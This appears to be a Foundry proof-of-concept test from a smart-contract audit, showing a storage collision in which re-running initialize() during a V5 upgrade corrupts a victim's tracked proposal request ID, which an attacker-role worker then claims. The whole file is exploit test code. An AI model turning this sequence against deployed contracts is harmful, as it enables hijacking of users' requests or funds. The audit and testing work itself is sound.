// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        _victim(victim);
        _attacker(workerAddress);
        _impact("token_decimals", 18);

        // 1. Victim creates a proposal request (pre-upgrade state)
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(
            projectId, "cmVjUGFyYW0=", "https://server.crestal.network"
        );
        assertEq(blueprint.getLatestProposalRequestID(victim), reqId);

        // 2. Simulate V5 upgrade re-initialization writing EIP-712 state
        blueprint.initialize();

        // 3. Victim's tracked request ID should be corrupted by overlapping write
        assertNotEq(
            blueprint.getLatestProposalRequestID(victim),
            reqId,
            "latestProposalRequestID survived the V5 re-initialization - no collision"
        );

        // 4. Attacker picks up the orphaned request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);
    }
}
